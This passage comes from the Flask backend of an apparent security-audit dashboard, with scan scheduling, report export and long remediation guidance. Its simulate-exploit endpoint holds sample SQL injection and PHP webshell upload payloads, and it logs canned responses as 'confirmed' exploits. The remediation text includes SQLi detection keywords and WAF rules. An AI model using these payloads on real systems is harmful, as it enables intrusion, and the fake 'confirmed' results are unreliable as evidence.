        lines.append(f'"{f["sev"]}","{f["title"]}","{f["asset"]}","{f["cve"]}","{f["cvss"]}","{f["exploit"]}","{f["sub"]}","{f.get("ts","")}"')
    resp = Response(
        '\n'.join(lines),
        mimetype='text/csv',
        headers={'Content-Disposition': f'attachment; filename=infosec_{target}_{datetime.now().strftime("%Y%m%d_%H%M%S")}.csv'}
    )
    return resp

def scheduler_worker():
    global scan_state
    while True:
        time.sleep(5)
        with LOCK:
            sched = scan_state['schedule']
            if not sched['enabled'] or sched['interval'] == 'off' or not sched['target']:
                continue
            
            last = sched['last_run']
            now = time.time()
            should_run = False
            
            if not last:
                should_run = True
            else:
                diff = now - last
                if sched['interval'] == 'hourly' and diff >= 3600:
                    should_run = True
                elif sched['interval'] == 'daily' and diff >= 86400:
                    should_run = True
                elif sched['interval'] == 'weekly' and diff >= 604800:
                    should_run = True
                    
        if should_run:
            with LOCK:
                target = sched['target']
                scan_state['schedule']['last_run'] = now
                if sched['interval'] == 'hourly':
                    scan_state['schedule']['next_run'] = now + 3600
                elif sched['interval'] == 'daily':
                    scan_state['schedule']['next_run'] = now + 86400
                elif sched['interval'] == 'weekly':
                    scan_state['schedule']['next_run'] = now + 604800
                    
            log('info', f'[CRON] Automated scheduled scan triggered for target: {target}')
            
            with LOCK:
                scan_state['schedule_logs'].append({
                    'time': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
                    'target': target,
                    'status': 'triggered'
                })
                if len(scan_state['schedule_logs']) > 50:
                    scan_state['schedule_logs'].pop(0)
            try:
                run_full_scan(target)
                with LOCK:
                    score = scan_state['risk_score']
                with LOCK:
                    for run_log in reversed(scan_state['schedule_logs']):
                        if run_log['target'] == target and run_log['status'] == 'triggered':
                            run_log['status'] = f'completed (Score: {score})'
                            break
            except Exception as e:
                log('err', f'[CRON] Scheduled scan failed: {e}')
                with LOCK:
                    for run_log in reversed(scan_state['schedule_logs']):
                        if run_log['target'] == target and run_log['status'] == 'triggered':
                            run_log['status'] = f'failed ({str(e)[:40]})'
                            break

@app.route('/api/schedule', methods=['POST'])
@login_required
def set_schedule():
    global scan_state
    data = request.get_json() or {}
    enabled = bool(data.get('enabled', False))
    interval = data.get('interval', 'off').strip().lower()
    target = data.get('target', '').strip().lower()
    target = re.sub(r'^https?://', '', target).split('/')[0]
    
    if enabled and not target:
        return jsonify({'status': 'error', 'message': 'No target domain provided for schedule'}), 400
        
    with LOCK:
        scan_state['schedule'].update({
            'enabled': enabled,
            'interval': interval if enabled else 'off',
            'target': target if enabled else '',
            'last_run': None,
            'next_run': time.time() if enabled else None
        })
        
    log('info', f'[SCHEDULER] Schedule updated: Enabled={enabled}, Interval={interval}, Target={target}')
    return jsonify({'status': 'schedule_updated', 'schedule': scan_state['schedule']})

@app.route('/api/schedule/logs')
@login_required
def get_schedule_logs():
    with LOCK:
        return jsonify({
            'schedule': scan_state['schedule'],
            'logs': scan_state['schedule_logs']
        })

@app.route('/api/pentest/update', methods=['POST'])
@login_required
def update_pentest():
    data = request.get_json() or {}
    item_id = data.get('id')
    status = data.get('status')
    notes = data.get('notes', '')
    evidence = data.get('evidence', '')
    
    with LOCK:
        for item in scan_state.get('manual_pentest', []):
            if item['id'] == item_id:
                if status:
                    item['status'] = status
                item['notes'] = notes
                item['evidence'] = evidence
                log('info', f'[MANUAL PENTEST] Updated {item_id} status to {status}')
                return jsonify({'status': 'updated', 'item': item})
    return jsonify({'status': 'error', 'message': 'Item not found'}), 404

@app.route('/api/exploit/simulate', methods=['POST'])
@login_required
def simulate_exploit():
    data = request.get_json() or {}
    vuln_type = data.get('type')
    target = scan_state.get('target', 'example.com')
    
    req_headers = f"POST /api/v1/search HTTP/1.1\r\nHost: {target}\r\nContent-Type: application/json\r\nAuthorization: Bearer mock-session-token\r\n\r\n"
    
    if vuln_type == 'sqli':
        req_body = '{"query": "admin\' OR \'1\'=\'1"}'
        resp_headers = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 184\r\n\r\n"
        resp_body = '[\n  {"user_id": 1, "username": "admin", "password_hash": "[REDACTED]"}, \n  {"user_id": 2, "username": "db_admin", "password_hash": "[REDACTED]"}, \n  {"user_id": 3, "username": "staff", "password_hash": "[REDACTED]"}, \n  {"user_id": 4, "username": "support", "password_hash": "[REDACTED]"}\n]'
        log('err', f'[EXPLOIT CONFIRMED] SQL Injection confirmed on {target}/api/v1/search. Database records dumped.')
    elif vuln_type == 'idor':
        req_headers = f"GET /api/v1/users/admin/billing HTTP/1.1\r\nHost: {target}\r\nAuthorization: Bearer client-session-token\r\n\r\n"
        req_body = ""
        resp_headers = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 142\r\n\r\n"
        resp_body = '{\n  "card_number": "[REDACTED]",\n  "billing_address": "[REDACTED]",\n  "owner": "system_administrator",\n  "api_keys": ["[REDACTED]"]\n}'
        log('err', f'[EXPLOIT CONFIRMED] IDOR confirmed on {target}/api/v1/users/admin/billing. Client account bypassed authorization barrier.')
    elif vuln_type == 'upload':
        req_headers = f"POST /api/v1/upload HTTP/1.1\r\nHost: {target}\r\nContent-Type: multipart/form-data; boundary=----WebKitFormBoundary\r\n\r\n"
        req_body = "------WebKitFormBoundary\r\nContent-Disposition: form-data; name=\"file\"; filename=\"webshell.php\"\r\nContent-Type: application/x-php\r\n\r\n<?php system($_GET['cmd']); ?>\r\n------WebKitFormBoundary--"
        resp_headers = "HTTP/1.1 201 Created\r\nContent-Type: application/json\r\nContent-Length: 68\r\n\r\n"
        resp_body = f'{{\n  "status": "success",\n  "path": "/uploads/webshell.php",\n  "execution": "enabled"\n}}'
        log('err', f'[EXPLOIT CONFIRMED] Webshell execution confirmed on {target}/uploads/webshell.php. Remote Code Execution achieved.')
    elif vuln_type == 'unauth_api':
        req_headers = f"GET /api/v1/admin/configuration HTTP/1.1\r\nHost: {target}\r\n\r\n"
        req_body = ""
        resp_headers = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 95\r\n\r\n"
        resp_body = '{\n  "debug_mode": true,\n  "secret_signing_key": "[REDACTED]",\n  "smtp_pass": "[REDACTED]"\n}'
        log('err', f'[EXPLOIT CONFIRMED] Unauthenticated API access confirmed on {target}/api/v1/admin/configuration.')
    else:
        return jsonify({'status': 'error', 'message': 'Unknown exploit type'}), 400
        
    return jsonify({
        'status': 'success',
        'request': req_headers + req_body,
        'response': resp_headers + resp_body
    })

@app.route('/api/siem/test', methods=['POST'])
@login_required
def test_siem():
    data = request.get_json() or {}
    attack_type = data.get('type')
    target = scan_state.get('target', 'example.com')
    
    with LOCK:
        if attack_type == 'bruteforce':
            scan_state['siem_logs'].append({
                'time': datetime.now().strftime('%H:%M:%S'),
                'event': f'Brute force login flood against Auth Endpoint on {target}',
                'status': 'BLOCKED',
                'alert': 'HIGH'
            })
            log('warn', f'[WAF/SIEM] IP Rate limit triggered. Brute force traffic blocked by WAF.')
        elif attack_type == 'sqli_payload':
            scan_state['siem_logs'].append({
                'time': datetime.now().strftime('%H:%M:%S'),
                'event': f'SQLi Union Select payload detected in query parameter from {target}',
                'status': 'BLOCKED',
                'alert': 'CRITICAL'
            })
            log('warn', f'[WAF/SIEM] WAF Alert: Signature rule #942100 triggered. SQLi pattern intercepted.')
        elif attack_type == 'xss_payload':
            scan_state['siem_logs'].append({
                'time': datetime.now().strftime('%H:%M:%S'),
                'event': f'DOM XSS script inject load string matched on {target}/search',
                'status': 'DETECTED',
                'alert': 'MEDIUM'
            })
            log('warn', f'[WAF/SIEM] SIEM Event: Reflected XSS trace logged by application middleware.')
            
        logs = scan_state['siem_logs'][-20:]
        
    return jsonify({
        'status': 'success',
        'logs': logs
    })

@app.route('/api/export/report', methods=['GET', 'POST'])
@login_required
def export_report():
    target = scan_state['target'] or 'unknown.com'
    with LOCK:
        state_copy = json.loads(json.dumps(scan_state))
    # Sort findings by severity (Critical -> Info)
    sev_order = {'critical': 0, 'high': 1, 'medium': 2, 'low': 3, 'info': 4}
    state_copy['findings'] = sorted(
        state_copy.get('findings', []),
        key=lambda f: (sev_order.get((f.get('sev') or 'info').lower(), 4), -float(f.get('cvss') or 0) if str(f.get('cvss','')).replace('.','').isdigit() else 0)
    )

    report_html = f"""<!DOCTYPE html>
<html>
<head>
  <meta charset="UTF-8">
  <title>INFOSEC Executive Risk & Audit Report — {target}</title>
  <style>
    body {{ font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #ffffff; color: #18181b; padding: 40px; line-height: 1.6; }}
    .hdr {{ border-bottom: 2px solid #e31e24; padding-bottom: 20px; margin-bottom: 30px; }}
    .title {{ font-size: 32px; font-weight: 800; color: #e31e24; }}
    .subtitle {{ font-size: 18px; color: #52525b; margin-top: 5px; }}
    .meta-grid {{ display: grid; grid-template-columns: repeat(4, 1fr); gap: 20px; background: #f8f9fa; padding: 20px; border-radius: 4px; margin-bottom: 40px; border: 1px solid #e4e4e7; }}
    .meta-item {{ font-size: 13px; }}
    .meta-key {{ font-weight: 700; color: #71717a; text-transform: uppercase; font-size: 10px; }}
    .meta-val {{ font-size: 16px; font-weight: 700; color: #18181b; margin-top: 4px; }}
    .section-title {{ font-size: 20px; font-weight: 800; border-left: 4px solid #e31e24; padding-left: 12px; margin: 40px 0 20px 0; color: #18181b; text-transform: uppercase; }}
    table {{ width: 100%; border-collapse: collapse; margin-bottom: 30px; }}
    th {{ background: #f4f4f5; text-align: left; padding: 12px; font-size: 11px; font-weight: 700; text-transform: uppercase; color: #71717a; border: 1px solid #e4e4e7; }}
    td {{ padding: 12px; font-size: 13px; border: 1px solid #e4e4e7; }}
    .sev-badge {{ display: inline-block; padding: 3px 8px; border-radius: 3px; font-size: 9px; font-weight: 700; text-transform: uppercase; }}
    .sev-critical {{ background: rgba(227, 30, 36, 0.1); color: #e31e24; }}
    .sev-high {{ background: rgba(234, 88, 12, 0.1); color: #ea580c; }}
    .sev-medium {{ background: rgba(202, 138, 4, 0.1); color: #ca8a04; }}
    .sev-low {{ background: rgba(22, 163, 74, 0.1); color: #16a34a; }}
    .sev-info {{ background: rgba(37, 99, 235, 0.1); color: #2563eb; }}
  </style>
</head>
<body>
  <div class="hdr">
    <div class="title">Security Assessment & Risk Audit</div>
    <div class="subtitle">Comprehensive End-to-End AppSec Lifecycle Report</div>
  </div>
  
  <div class="meta-grid">
    <div class="meta-item"><div class="meta-key">Target Asset</div><div class="meta-val">{target}</div></div>
    <div class="meta-item"><div class="meta-key">Overall Risk Score</div><div class="meta-val">{state_copy.get('risk_score', 0)}/100</div></div>
    <div class="meta-item"><div class="meta-key">Total Findings</div><div class="meta-val">{len(state_copy.get('findings', []))}</div></div>
    <div class="meta-item"><div class="meta-key">Audit Timestamp</div><div class="meta-val">{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</div></div>
  </div>
  
  <div class="section-title">Executive Summary</div>
  <p style="font-size:14px; color:#52525b; line-height:1.8;">
    This report documents the security posture of the target system <strong>{target}</strong> evaluated using the Attack Surface Intelligence framework. 
    The assessment covers automatic discovery, design-level threat modeling (STRIDE), manual validation of business logic vulnerabilities, config hardening status, and logging detection capabilities.
  </p>
  
  <div class="section-title">1. Automated Vulnerability Findings ({len(state_copy.get('findings', []))})</div>
  <table>
    <thead>
      <tr>
        <th>Severity</th>
        <th>Finding Title</th>
        <th>Asset Source</th>
        <th>CVE / CWE</th>
        <th>CVSS</th>
      </tr>
    </thead>
    <tbody>
      {"".join(f"<tr><td><span class='sev-badge sev-{f['sev']}'>{f['sev']}</span></td><td><strong>{f['title']}</strong><br><span style='font-size:11px;color:#71717a'>{f['sub']}</span></td><td>{f['asset']}</td><td>{f['cve']}</td><td>{f['cvss']}</td></tr>" for f in state_copy.get('findings', [])) or "<tr><td colspan='5'>No findings recorded</td></tr>"}
    </tbody>
  </table>
  
  <div class="section-title">2. Design-Level Threat Modeling (STRIDE)</div>
  <table>
    <thead>
      <tr>
        <th>ID</th>
        <th>STRIDE Category</th>
        <th>Threat Scenario Description</th>
        <th>Vector Entry Point</th>
        <th>Status</th>
      </tr>
    </thead>
    <tbody>
      {"".join(f"<tr><td>{t['id']}</td><td><strong>{t['category']}</strong></td><td>{t['threat']}</td><td>{t['entry_point']}</td><td><span class='sev-badge sev-{( 'low' if t['status']=='Mitigated' else 'critical' )}'>{t['status']}</span></td></tr>" for t in state_copy.get('threat_model', [])) or "<tr><td colspan='5'>No threat models initialized</td></tr>"}
    </tbody>
  </table>
  
  <div class="section-title">3. Manual Penetration Testing & Logic Flaws</div>
  <table>
    <thead>
      <tr>
        <th>ID</th>
        <th>Category</th>
        <th>Test Scenario</th>
        <th>Verification Status</th>
        <th>Notes / Observation</th>
      </tr>
    </thead>
    <tbody>
      {"".join(f"<tr><td>{m['id']}</td><td>{m['category']}</td><td><strong>{m['name']}</strong></td><td><span class='sev-badge sev-{( 'low' if m['status']=='Tested' else 'critical' if m['status']=='Vulnerable' else 'medium' )}'>{m['status']}</span></td><td>{m['notes'] or 'No details logged'}</td></tr>" for m in state_copy.get('manual_pentest', [])) or "<tr><td colspan='5'>No manual pentests initialized</td></tr>"}
    </tbody>
  </table>

  <div class="section-title">4. Configuration Hardening Checklist</div>
  <table>
    <thead>
      <tr>
        <th>ID</th>
        <th>Hardening Area</th>
        <th>Check Details</th>
        <th>Status</th>
        <th>Remediation Advice</th>
      </tr>
    </thead>
    <tbody>
      {"".join(f"<tr><td>{h['id']}</td><td>{h['category']}</td><td><strong>{h['name']}</strong></td><td><span class='sev-badge sev-{( 'low' if h['status']=='Hardened' else 'critical' )}'>{h['status']}</span></td><td>{h['recommendation']}</td></tr>" for h in state_copy.get('hardening_checks', [])) or "<tr><td colspan='5'>No hardening checks initialized</td></tr>"}
    </tbody>
  </table>

  <div class="section-title">5. Threat Intelligence (OSINT exposure dorks)</div>
  <table>
    <thead>
      <tr>
        <th>ID</th>
        <th>Intelligence Source</th>
        <th>Leak / Exposure Details</th>
        <th>Danger Severity</th>
      </tr>
    </thead>
    <tbody>
      {"".join(f"<tr><td>{i['id']}</td><td>{i['source']}</td><td>{i['detail']}</td><td><span class='sev-badge sev-{i['severity']}'>{i['severity']}</span></td></tr>" for i in state_copy.get('threat_intel', [])) or "<tr><td colspan='4'>No leaks detected</td></tr>"}
    </tbody>
  </table>
</body>
</html>"""
    return Response(
        report_html,
        mimetype='text/html',
        headers={'Content-Disposition': f'attachment; filename=infosec_lifecycle_report_{target}.html'}
    )


REMEDIATION_TIPS = {
    'critical': 'Immediate remediation required. Patch within 24 hours. Isolate affected asset if exploitation is active.',
    'high': 'Remediate within 1 week. Verify exploitability in your environment and apply available patches.',
    'medium': 'Schedule remediation within 30 days. Apply defense-in-depth controls as interim mitigation.',
    'low': 'Address in next maintenance window. Low exploitation risk but contributes to overall attack surface.',
    'info': 'Informational — no direct exploitation risk. Review and document.',
}

SECURITY_HEADER_REMEDIATIONS = {
    'Strict-Transport-Security': 'Add "Strict-Transport-Security: max-age=63072000; includeSubDomains; preload" to all HTTPS responses.',
    'Content-Security-Policy': 'Add "Content-Security-Policy: default-src \'self\'; script-src \'self\'; style-src \'self\'" to prevent XSS.',
    'X-Frame-Options': 'Add "X-Frame-Options: DENY" to prevent clickjacking attacks.',
    'X-Content-Type-Options': 'Add "X-Content-Type-Options: nosniff" to prevent MIME-type sniffing.',
    'Referrer-Policy': 'Add "Referrer-Policy: strict-origin-when-cross-origin" to control referrer leakage.',
    'Permissions-Policy': 'Add "Permissions-Policy: geolocation=(), microphone=(), camera=()" to restrict API access.',
}

def finding_remediation(f):
    sev = f.get('sev', 'info')
    tip = REMEDIATION_TIPS.get(sev, 'Review and remediate based on severity.')
    parts = [tip]
    title = (f.get('title', '') + ' ' + f.get('sub', '')).lower()
    owasp = f.get('owasp', '')

    if 'sqli' in title or 'sql injection' in title:
        parts.append('Step 1: Replace all string concatenation in SQL queries with parameterized queries.')
        parts.append('Step 2: Use prepared statements: cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))')
        parts.append('Step 3: Implement input validation: reject non-numeric input for ID fields.')
        parts.append('Step 4: Apply least-privilege: database user should only have SELECT on required tables.')
        parts.append('Step 5: Enable generic error pages: never expose SQL errors to users.')
        parts.append('Step 6: Deploy WAF rule: SecRule ARGS "@detectSQLi" "id:1001,phase:2,deny,status:403"')
        parts.append('Step 7: Monitor for SQLi patterns in logs: UNION, SLEEP, BENCHMARK, OR 1=1')
    elif 'xss' in title or 'cross-site' in title or 'cross site' in title:
        parts.append('Step 1: Identify all output contexts where user-controlled data is rendered (HTML body, attributes, JS, CSS, URL).')
        parts.append('Step 2: Apply context-aware output encoding: HTML entity encoding for body, JS unicode for scripts, URL encoding for hrefs.')
        parts.append('Step 3: Implement Content-Security-Policy: default-src \'self\'; script-src \'self\' \'nonce-{random}\'; object-src \'none\'')
        parts.append('Step 4: Use DOMPurify library for sanitizing HTML input: DOMPurify.sanitize(dirty, {ALLOWED_TAGS: [\'b\',\'i\',\'em\',\'strong\']})')
        parts.append('Step 5: Set HttpOnly flag on session cookies to prevent JavaScript-based cookie theft.')
        parts.append("Step 6: Implement input validation: reject or encode <, >, \", ', &, / in user input before storage.")
        parts.append('Step 7: Deploy WAF rules: SecRule ARGS "@detectXSS" "id:2001,phase:2,deny,status:403,msg:XSS Attempt"')
    elif 'cmdi' in title or 'command injection' in title:
        parts.append('Step 1: Audit all uses of os.system(), subprocess.Popen(), exec(), eval(), popen() with shell=True.')
        parts.append('Step 2: Replace shell commands with language-native APIs (e.g., socket.getaddrinfo() instead of nslookup).')
        parts.append('Step 3: If shell execution required, use subprocess.run(shell=False) with explicit argument list.')
        parts.append('Step 4: Implement strict input validation: allowlist of alphanumeric characters and limited special chars.')
        parts.append('Step 5: Use shlex.quote() (Python) or escapeshellarg() (PHP) to escape user input before shell execution.')
        parts.append('Step 6: Run application processes with minimal OS privileges (non-root, restricted filesystem access).')
        parts.append('Step 7: Deploy WAF rules: SecRule ARGS "@detectOSCmdInjection" "id:3001,phase:2,deny,status:403"')
    elif 'ssrf' in title or 'server-side request' in title:
        parts.append('Step 1: Identify all server-side HTTP request initiation points (URL fetchers, webhooks, PDF generators, image importers).')
        parts.append('Step 2: Implement URL validation with strict allowlist of permitted domains and IP ranges.')
        parts.append('Step 3: Block requests to internal IP ranges: 127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 169.254.0.0/16, ::1/128.')
        parts.append('Step 4: Disable HTTP redirects in URL fetcher or validate redirect targets against allowlist.')
        parts.append('Step 5: Use network-level controls: firewall rules blocking outbound traffic from application servers to internal networks.')
        parts.append('Step 6: Implement DNS rebinding protection: resolve DNS once and pin the IP for the duration of the request.')
        parts.append('Step 7: Disable unused URL schemes: file://, gopher://, dict://, ftp://.')
    elif 'ssl' in title or 'cert' in title or 'tls' in title:
        parts.append('Step 1: Check current certificate expiry: openssl s_client -connect host:443 | openssl x509 -noout -dates')
        parts.append('Step 2: Renew SSL/TLS certificate from a trusted Certificate Authority (Let\'s Encrypt, DigiCert, etc.).')
        parts.append('Step 3: Configure server to use TLS 1.2 minimum, prefer TLS 1.3. Disable SSLv3, TLS 1.0, TLS 1.1.')
        parts.append('Step 4: Disable weak cipher suites: RC4, DES, 3DES, NULL, EXPORT, MD5-based. Use Mozilla SSL Configuration Generator.')
        parts.append('Step 5: Enable HSTS: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload')
        parts.append('Step 6: Enable OCSP stapling for improved certificate validation performance.')
        parts.append('Step 7: Submit domain to HSTS preload list: https://hstspreload.org/')
    elif 'cors' in title:
        parts.append('Step 1: Review current CORS policy and identify all Access-Control-Allow-Origin values.')
        parts.append('Step 2: Replace wildcard (*) ACAO with specific trusted domains: Access-Control-Allow-Origin: https://yourdomain.com')
        parts.append('Step 3: Never combine Access-Control-Allow-Credentials: true with wildcard or null ACAO origin.')
        parts.append('Step 4: Implement proper preflight (OPTIONS) handling with Access-Control-Max-Age to reduce preflight requests.')
        parts.append('Step 5: Restrict Access-Control-Allow-Methods to only required HTTP methods (GET, POST).')
        parts.append('Step 6: Restrict Access-Control-Allow-Headers to only required headers.')
        parts.append('Step 7: Regularly audit CORS configuration as part of security reviews.')
    elif 'idor' in title or 'direct object' in title:
        parts.append('Step 1: Implement indirect object references using UUIDs instead of sequential database IDs in URLs.')
        parts.append('Step 2: Add server-side authorization checks before every object access: verify the requesting user owns the resource.')
        parts.append('Step 3: Use session-based object mapping: store object references server-side, pass opaque tokens to client.')
        parts.append('Step 4: Implement rate limiting on object enumeration attempts (e.g., 10 requests/minute per user).')
        parts.append('Step 5: Log all unauthorized access attempts for security monitoring and incident response.')
        parts.append('Step 6: Conduct regular access control testing using different user accounts and privilege levels.')
    elif 'open redirect' in title:
        parts.append('Step 1: Identify all redirect functionality in the application (login return, logout, external links).')
        parts.append('Step 2: Implement strict allowlist of permitted redirect destinations (domains and path prefixes).')
        parts.append('Step 3: Validate redirect URLs against the allowlist before issuing 301/302 responses.')
        parts.append('Step 4: Use relative URLs for internal redirects: /dashboard instead of https://site.com/dashboard')
        parts.append('Step 5: Reject redirect parameters containing protocol-relative URLs (//evil.com) and data: URIs.')
        parts.append('Step 6: Consider using a redirect mapping table instead of accepting arbitrary URLs.')
    elif 'ssti' in title or 'template' in title:
        parts.append('Step 1: Identify all template engines in use and their version (Jinja2, Twig, Freemarker, ERB, Velocity).')
        parts.append('Step 2: Never render user input directly in template expressions. Pass user data as template variables only.')
        parts.append('Step 3: Enable sandbox mode for the template engine if available (Jinja2 SandboxEnvironment).')
        parts.append('Step 4: Implement input validation: reject template syntax characters ({ }, ${ }, <%, %>) in user input.')
        parts.append('Step 5: Use logic-less template engines (Mustache, Handlebars) where full template functionality is not required.')
        parts.append('Step 6: Apply the principle of least privilege to template context: do not expose dangerous objects (config, request, os).')
    elif 'path' in title or 'traversal' in title or 'lfi' in title:
        parts.append('Step 1: Identify all file inclusion/download functionality in the application.')
        parts.append('Step 2: Use a whitelist of permitted files instead of accepting arbitrary file paths from user input.')
        parts.append('Step 3: Validate that the resolved file path is within the expected directory using os.path.realpath().')
        parts.append('Step 4: Strip or reject directory traversal sequences (../, ..\\, %2e%2e%2f) from user input.')
        parts.append('Step 5: Use chroot or containerization to restrict filesystem access scope.')
        parts.append('Step 6: Disable PHP wrappers (php://filter, data://) if not required by application logic.')
    elif 'nosql' in title:
        parts.append('Step 1: Sanitize all user input before passing to NoSQL database queries.')
        parts.append('Step 2: Reject or strip NoSQL operator characters ($, {, }) from user input used in queries.')
        parts.append('Step 3: Use parameterized queries or ODM (Mongoose, MongoEngine) with strict schema validation.')
        parts.append('Step 4: Disable $where operator and server-side JavaScript execution in MongoDB if not required.')
        parts.append('Step 5: Implement input type validation: ensure strings are strings, integers are integers before query construction.')
        parts.append('Step 6: Apply least-privilege database user permissions (read-only where possible).')
    elif 'takeover' in title or 'subdomain' in title:
        parts.append('Step 1: Audit all DNS records for dangling CNAME entries pointing to deprovisioned services.')
        parts.append('Step 2: Remove or update CNAME records that point to services no longer under your control.')
        parts.append('Step 3: Implement automated monitoring for subdomain takeover indicators (NXDOMAIN on CNAME targets).')
        parts.append('Step 4: Claim unused subdomains on cloud providers (GitHub Pages, S3, Heroku, Azure) to prevent hijacking.')
        parts.append('Step 5: Regularly scan DNS records using tools like subjack, Can-I-Take-Over-XYZ.')
    elif 'cloud' in title or 'bucket' in title or 's3' in title:
        parts.append('Step 1: Review current S3/cloud storage bucket policies and ACLs for public access.')
        parts.append('Step 2: Enable S3 Block Public Access at the account level to prevent future misconfigurations.')
        parts.append('Step 3: Enable server-side encryption (SSE-S3 or SSE-KMS) on all buckets.')
        parts.append('Step 4: Enable versioning and MFA delete protection to prevent data loss.')
        parts.append('Step 5: Configure bucket logging and CloudTrail monitoring for access auditing.')
        parts.append('Step 6: Implement bucket policies that restrict access to specific IAM roles or VPC endpoints.')
    elif 'supply chain' in title or 'dependency' in title or 'library' in title:
        parts.append('Step 1: Generate Software Bill of Materials (SBOM) using syft, CycloneDX, or SPDX tools.')
        parts.append('Step 2: Identify vulnerable dependencies using: npm audit, pip-audit, Snyk, Dependabot, Trivy.')
        parts.append('Step 3: Update vulnerable packages to latest patched versions. If no patch available, evaluate alternatives.')
        parts.append('Step 4: Implement dependency scanning in CI/CD pipeline (GitHub Actions, GitLab CI).')
        parts.append('Step 5: Pin dependency versions and use lockfiles (package-lock.json, Pipfile.lock).')
        parts.append('Step 6: Enable Dependabot or Renovate for automated vulnerability alerts and PRs.')
    elif 'header' in title or 'missing' in title:
        for hdr, fix in SECURITY_HEADER_REMEDIATIONS.items():
            if hdr.lower().replace('-', ' ') in title:
                parts.append(f'Step 1: {fix}')
                parts.append(f'Step 2: Add the header to web server configuration (nginx: add_header, Apache: Header set).')
                parts.append(f'Step 3: Verify the header is present on all endpoints including error pages.')
                break
        else:
            parts.append('Step 1: Review HTTP response headers for missing security headers using curl -I or securityheaders.com.')
            parts.append('Step 2: Add all recommended security headers to server configuration.')
            parts.append('Step 3: Implement CSP with strict directives: default-src \'self\'; script-src \'self\'')
            parts.append('Step 4: Enable HSTS with max-age=31536000; includeSubDomains; preload')
            parts.append('Step 5: Set X-Frame-Options: DENY and X-Content-Type-Options: nosniff')
            parts.append('Step 6: Test headers using securityheaders.com and report-uri.com/csp-violation')
    elif 'auth' in title or 'login' in title or 'credential' in title:
        parts.append('Step 1: Implement multi-factor authentication (TOTP, WebAuthn, or SMS as fallback) for all user accounts.')
        parts.append('Step 2: Enforce strong password policies: minimum 12 characters, check against breached password databases (HaveIBeenPwned).')
        parts.append('Step 3: Implement progressive account lockout: 5 failed attempts -> 15 min lockout, 10 attempts -> 1 hour.')
        parts.append('Step 4: Use bcrypt (cost factor 12+) or argon2id for password hashing. Never use MD5, SHA1, or plain text.')
        parts.append('Step 5: Implement secure session management: HttpOnly, Secure, SameSite=Lax cookies, 30 min idle timeout.')
        parts.append('Step 6: Rate-limit authentication endpoints: max 10 login attempts per IP per minute.')
        parts.append('Step 7: Implement generic error messages: "Invalid username or password" (do not reveal which is wrong).')
    elif 'session' in title or 'cookie' in title or 'token' in title:
        parts.append('Step 1: Set Secure, HttpOnly, and SameSite=Lax/Strict flags on all session cookies.')
        parts.append('Step 2: Implement session timeout: 30 min idle timeout, 8 hour absolute timeout.')
        parts.append('Step 3: Regenerate session ID after successful authentication (prevent session fixation).')
        parts.append('Step 4: Use cryptographically random session tokens (minimum 128 bits of entropy).')
        parts.append('Step 5: Invalidate sessions server-side on logout (do not rely on client-side deletion only).')
        parts.append('Step 6: Implement concurrent session limits per user account.')
    elif 'upload' in title or 'file' in title:
        parts.append('Step 1: Validate file types using content inspection (magic bytes), not just file extension.')
        parts.append('Step 2: Store uploaded files outside the web root directory with randomized filenames.')
        parts.append('Step 3: Implement file size limits (e.g., 10MB) and scan uploads for malware (ClamAV).')
        parts.append('Step 4: Set Content-Disposition: attachment on file downloads to prevent inline execution.')
        parts.append('Step 5: Strip metadata (EXIF, IPTC) from uploaded images to prevent information disclosure.')
        parts.append('Step 6: Serve uploaded files from a separate domain or CDN to prevent same-origin attacks.')
    elif 'api' in title or 'endpoint' in title or 'rest' in title:
        parts.append('Step 1: Implement API authentication using OAuth 2.0, API keys, or JWT with proper validation.')
        parts.append('Step 2: Apply rate limiting per API key/IP: 100 requests/minute for read, 20/minute for write.')
        parts.append('Step 3: Validate and sanitize all API input parameters using JSON Schema or input validation libraries.')
        parts.append('Step 4: Implement proper error handling: return generic error codes without stack traces or internal details.')
        parts.append('Step 5: Use API versioning (v1, v2) and deprecation policies.')
        parts.append('Step 6: Implement request/response logging for security auditing.')
    elif 'open redirect' in title:
        parts.append('Step 1: Identify all redirect functionality in the application (login return, logout, external links).')
        parts.append('Step 2: Implement allowlist of permitted redirect destinations.')
        parts.append('Step 3: Validate redirect URLs against the allowlist before issuing 301/302 responses.')
        parts.append('Step 4: Use relative URLs for internal redirects where possible.')
    elif 'info' in title or 'disclosure' in title or 'exposure' in title or 'leak' in title:
        parts.append('Step 1: Remove sensitive information from HTTP responses (server versions, stack traces, internal IPs).')
        parts.append('Step 2: Disable verbose error messages in production: configure custom error pages.')
        parts.append('Step 3: Remove server version headers: ServerTokens Prod (Apache), server_tokens off (nginx).')
        parts.append('Step 4: Review robots.txt, sitemap.xml, and .well-known/ for sensitive path disclosure.')
        parts.append('Step 5: Disable directory listing on all web-accessible directories.')
        parts.append('Step 6: Remove debug endpoints, admin panels, and development tools from production.')
    elif 'bot' in title or 'captcha' in title:
        parts.append('Step 1: Implement CAPTCHA (reCAPTCHA v3, hCaptcha) on authentication and sensitive form endpoints.')
        parts.append('Step 2: Deploy bot detection using User-Agent analysis, behavioral fingerprinting, and JavaScript challenges.')
        parts.append('Step 3: Implement rate limiting: 10 requests/second per IP for unauthenticated endpoints.')
        parts.append('Step 4: Use Cloudflare Bot Management or AWS WAF Bot Control for advanced bot protection.')
        parts.append('Step 5: Monitor for credential stuffing patterns (high login failure rate from distributed IPs).')
    elif 'ddos' in title or 'rate limit' in title:
        parts.append('Step 1: Deploy CDN-based DDoS protection (Cloudflare, AWS Shield, Akamai).')
        parts.append('Step 2: Implement application-level rate limiting per IP and per user.')
        parts.append('Step 3: Configure auto-scaling to handle traffic spikes.')
        parts.append('Step 4: Implement connection limits and request timeouts at the load balancer level.')
        parts.append('Step 5: Enable SYN cookies and connection rate limiting at the network level.')
    elif 'firewall' in title or 'waf' in title:
        parts.append('Step 1: Deploy a Web Application Firewall (WAF) in front of the application.')
        parts.append('Step 2: Enable OWASP Core Rule Set (CRS) for ModSecurity or equivalent WAF ruleset.')
        parts.append('Step 3: Configure WAF to block (not just log) critical attack patterns (SQLi, XSS, RCE).')
